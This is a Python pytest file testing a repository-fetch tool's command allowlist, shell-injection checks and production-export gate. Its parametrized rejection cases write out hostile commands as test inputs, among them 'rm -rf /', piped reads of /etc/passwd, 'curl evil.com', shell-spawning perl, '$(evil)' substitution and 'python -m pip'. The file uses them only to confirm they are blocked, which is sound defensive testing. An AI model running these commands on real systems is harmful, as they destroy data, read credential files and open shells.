import json

import pytest

from hub.fetch import (
    FetchError,
    _validate_command,
    clone_or_pull,
    export_command,
    fetch_all,
    _is_production_export,
    _live_gate_open,
)
from hub.cli import main as cli_main
from hub.registry import Producer, Registry


class FakeRunner:
    """Records (cmd, cwd) instead of executing, so fetch logic is tested offline."""

    def __init__(self):
        self.calls = []

    def __call__(self, cmd, cwd=None):
        self.calls.append((list(cmd), cwd))
        return None


def test_clone_or_pull_clones_when_absent(tmp_path):
    runner = FakeRunner()
    dest = tmp_path / "moneysweep-pr"
    action = clone_or_pull("jotaele44/moneysweep-pr", dest, runner=runner)
    assert action == "cloned"
    cmd, _ = runner.calls[0]
    assert cmd[:2] == ["git", "clone"]
    assert "https://github.com/jotaele44/moneysweep-pr.git" in cmd
    assert str(dest) in cmd


def test_clone_or_pull_pulls_when_present(tmp_path):
    runner = FakeRunner()
    dest = tmp_path / "repo"
    (dest / ".git").mkdir(parents=True)
    action = clone_or_pull("o/repo", dest, runner=runner)
    assert action == "pulled"
    cmd, _ = runner.calls[0]
    assert cmd[:3] == ["git", "-C", str(dest)]
    assert "pull" in cmd


def test_export_command_reads_federation_json(tmp_path):
    (tmp_path / "federation.json").write_text(json.dumps({
        "hub_callable_commands": {"export_canonical": "python3 scripts/federation_export.py --mode test"}
    }))
    assert export_command(tmp_path) == ["python3", "scripts/federation_export.py", "--mode", "test"]


def test_export_command_none_when_missing(tmp_path):
    assert export_command(tmp_path) is None  # no federation.json
    (tmp_path / "federation.json").write_text(json.dumps({"hub_callable_commands": {}}))
    assert export_command(tmp_path) is None  # no export_canonical key


def _registry(*producers):
    return Registry(hub="thehub-pr", schema_version="hub_registry_v1", producers=list(producers))


def test_fetch_all_clones_and_runs_export(tmp_path):
    # producer with a federation.json carrying an export command
    ws = tmp_path / "ws"
    base = ws / "aguayluz-pr"
    base.mkdir(parents=True)
    (base / ".git").mkdir()  # already present -> pull path
    (base / "federation.json").write_text(json.dumps({
        "hub_callable_commands": {"export_canonical": "python3 scripts/federation_export.py --mode production"},
        "federation_readiness_gate": {"ready_for_hub_live_execution": True},
    }))
    runner = FakeRunner()
    reg = _registry(Producer(program_id="aguayluz-pr", repo="jotaele44/aguayluz-pr", role="x"))
    results = fetch_all(reg, ws, run_export=True, runner=runner)

    assert results[0]["action"] == "pulled"
    assert results[0]["exported"] is True
    # both a git pull and the export command were issued
    assert any(c[0][:2] == ["git", "-C"] for c in runner.calls)
    export_calls = [c for c in runner.calls if c[0][0] == "python3"]
    assert export_calls and export_calls[0][1] == str(base)  # run in the repo dir


@pytest.mark.parametrize("bad_cmd", [
    "rm -rf /",
    "python3 scripts/export.py; rm -rf /",
    "python3 scripts/export.py | cat /etc/passwd",
    "python3 scripts/export.py & disown",
    "bash -c 'curl evil.com'",
    "ruby scripts/export.rb",
    "node scripts/export.js",
    "perl -e 'exec /bin/sh'",
    "python3 scripts/export.py > /tmp/out",
    "python3 $(evil)",
])
def test_validate_command_rejects_unsafe(bad_cmd):
    assert _validate_command(bad_cmd) is None


@pytest.mark.parametrize("safe_cmd,expected_first", [
    ("python3 scripts/export.py --mode test", "python3"),
    ("python scripts/export.py", "python"),
    ("uv run scripts/export.py", "uv"),
    ("pytest tests/", "pytest"),
    ("bash scripts/build.sh", "bash"),
    ("make export", "make"),
    # A script's own -c flag (after the script path) is the script's argv, not
    # python's -c, so it must still be allowed.
    ("python3 scripts/export.py -c config.yaml", "python3"),
    # Benign interpreter options before the script (e.g. -O) are fine.
    ("python3 -O scripts/export.py", "python3"),
    # Value-consuming options whose value precedes a real script path — the value
    # (`ignore` / `dev`) must not be mistaken for code execution.
    ("python3 -W ignore scripts/export.py", "python3"),
    ("python3 -X dev scripts/export.py", "python3"),
    ("python3 --check-hash-based-pycs=always scripts/export.py", "python3"),
    ("python3 -Wc scripts/export.py", "python3"),  # -W consumes "c", not python -c
])
def test_validate_command_allows_safe(safe_cmd, expected_first):
    tokens = _validate_command(safe_cmd)
    assert tokens is not None
    assert tokens[0] == expected_first


@pytest.mark.parametrize("bad_cmd", [
    # Inline code through an allowed python interpreter (bash -c was already
    # blocked; python -c was not). Shell metachars are avoided so these reach
    # the interpreter-specific checks.
    "python -c pass",
    "python3 -c import_os",
    "python -e pass",
    "python --command pass",
    "python3 --eval=pass",
    # Attached / combined short-option forms.
    "python -cpass",
    "python -Ic pass",
    "python -Icpass",
    # Module execution: pip / timeit / any module is arbitrary code or package
    # installation.
    "python -m pip",
    "python3 -m timeit",
    "python -mpip",
    "python -Im pip",
    # Program read from stdin.
    "python3 -",
    # Value-consuming options (-W arg / -X opt / --check-hash-based-pycs arg) must
    # not let a later -c/-m slip past by being mistaken for the script path.
    "python3 -W ignore -c pass",
    "python3 -X dev -m pip",
    "python3 -W ignore -X dev -mpip",
    "python3 -OW ignore -c pass",
    "python3 --check-hash-based-pycs always -m pip",
    # Path-qualified interpreter: basename is "python" but a $PATH/absolute path
    # would run a different binary than the allowlist intends.
    "/tmp/python evil.py",
    "./python evil.py",
])
def test_validate_command_rejects_code_execution(bad_cmd):
    assert _validate_command(bad_cmd) is None


def test_export_command_rejects_shell_injection(tmp_path):
    (tmp_path / "federation.json").write_text(json.dumps({
        "hub_callable_commands": {"export_canonical": "python3 scripts/export.py; rm -rf /"}
    }))
    assert export_command(tmp_path) is None


def test_export_command_rejects_disallowed_executable(tmp_path):
    (tmp_path / "federation.json").write_text(json.dumps({
        "hub_callable_commands": {"export_canonical": "curl https://evil.com"}
    }))
    assert export_command(tmp_path) is None


def test_fetch_run_real_subprocess(tmp_path):
    """End-to-end: allowlist + real subprocess.run without network or mocks.

    Uses a real in-tree no-op script (inline `python3 -c pass` is now rejected).
    """
    base = tmp_path / "producer"
    base.mkdir()
    (base / "export.py").write_text("")  # in-tree no-op export script
    (base / "federation.json").write_text(json.dumps({
        "hub_callable_commands": {"export_canonical": "python3 export.py"}
    }))
    reg = _registry(Producer(program_id="p", repo="o/p", role="x", local_path=str(base)))
    results = fetch_all(reg, tmp_path / "ws", run_export=True)
    assert results[0]["exported"] is True


@pytest.mark.parametrize(
    "manifest",
    [
        {},
        {"hub_callable_commands": {}},
        {"hub_callable_commands": {"export_canonical": "python3 export.py; false"}},
    ],
)
def test_fetch_run_fails_when_no_safe_export_command_exists(tmp_path, manifest):
    base = tmp_path / "producer"
    base.mkdir()
    (base / "federation.json").write_text(json.dumps(manifest))
    reg = _registry(Producer(program_id="p", repo="o/p", role="x", local_path=str(base)))

    with pytest.raises(FetchError, match="--run requested but no safe export_canonical command"):
        fetch_all(reg, tmp_path / "ws", run_export=True, runner=FakeRunner())


def test_fetch_cli_returns_failure_when_export_command_is_missing(tmp_path, capsys):
    base = tmp_path / "producer"
    base.mkdir()
    (base / "federation.json").write_text(json.dumps({"hub_callable_commands": {}}))
    registry = tmp_path / "registry.yaml"
    registry.write_text(
        "hub: thehub-pr\n"
        "schema_version: test\n"
        "producers:\n"
        "  - program_id: p\n"
        "    repo: o/p\n"
        "    role: test\n"
        f"    local_path: {base}\n"
    )

    code = cli_main([
        "fetch",
        "--registry", str(registry),
        "--root", str(tmp_path / "ws"),
        "--run",
    ])

    assert code == 1
    assert "ERROR: p: --run requested" in capsys.readouterr().err


def test_fetch_all_skips_clone_for_local_path(tmp_path):
    local = tmp_path / "checkout"
    local.mkdir()
    runner = FakeRunner()
    reg = _registry(Producer(
        program_id="p", repo="o/p", role="x", local_path=str(local),
    ))
    results = fetch_all(reg, tmp_path / "ws", run_export=False, runner=runner)
    assert results[0]["action"] == "local"
    assert results[0]["base"] == str(local)
    assert runner.calls == []  # no git invoked for a local_path producer


def _gated_producer(tmp_path, command, gate):
    base = tmp_path / "producer"
    base.mkdir()
    manifest = {"hub_callable_commands": {"export_canonical": command}}
    if gate is not None:
        manifest["federation_readiness_gate"] = gate
    (base / "federation.json").write_text(json.dumps(manifest))
    return _registry(Producer(program_id="p", repo="o/p", role="x", local_path=str(base)))


@pytest.mark.parametrize(
    "gate",
    [
        None,  # no gate block at all
        {},
        {"ready_for_hub_live_execution": False},
        {"ready_for_hub_live_execution": "true"},  # only a real boolean opens it
    ],
)
@pytest.mark.parametrize(
    "command",
    [
        "python3 scripts/federation_export.py --mode production",
        "python3 scripts/federation_export.py --mode=production",
    ],
)
def test_fetch_run_refuses_production_export_behind_closed_gate(tmp_path, command, gate):
    reg = _gated_producer(tmp_path, command, gate)
    runner = FakeRunner()

    with pytest.raises(FetchError, match="ready_for_hub_live_execution is not true"):
        fetch_all(reg, tmp_path / "ws", run_export=True, runner=runner)
    assert runner.calls == []  # the export never ran


def test_fetch_run_allows_production_export_behind_open_gate(tmp_path):
    reg = _gated_producer(
        tmp_path,
        "python3 scripts/federation_export.py --mode production",
        {"ready_for_hub_live_execution": True},
    )
    runner = FakeRunner()

    results = fetch_all(reg, tmp_path / "ws", run_export=True, runner=runner)
    assert results[0]["exported"] is True
    assert len(runner.calls) == 1


@pytest.mark.parametrize("gate", [None, {"ready_for_hub_live_execution": False}])
def test_fetch_run_allows_test_mode_export_behind_closed_gate(tmp_path, gate):
    reg = _gated_producer(tmp_path, "python3 scripts/federation_export.py --mode test", gate)
    runner = FakeRunner()

    results = fetch_all(reg, tmp_path / "ws", run_export=True, runner=runner)
    assert results[0]["exported"] is True


def test_fetch_without_run_never_reads_the_gate(tmp_path):
    reg = _gated_producer(tmp_path, "python3 scripts/federation_export.py --mode production", None)

    results = fetch_all(reg, tmp_path / "ws", run_export=False, runner=FakeRunner())
    assert results[0]["exported"] is False


def test_live_gate_open_is_closed_on_unreadable_manifest(tmp_path):
    assert _live_gate_open(tmp_path) is False  # no federation.json
    (tmp_path / "federation.json").write_text("{not json")
    assert _live_gate_open(tmp_path) is False
    (tmp_path / "federation.json").write_text("[]")
    assert _live_gate_open(tmp_path) is False


def test_is_production_export():
    assert _is_production_export(["python3", "x.py", "--mode", "production"])
    assert _is_production_export(["python3", "x.py", "--mode=production"])
    assert not _is_production_export(["python3", "x.py", "--mode", "test"])
    assert not _is_production_export(["python3", "x.py"])
    assert not _is_production_export(["python3", "x.py", "--mode"])
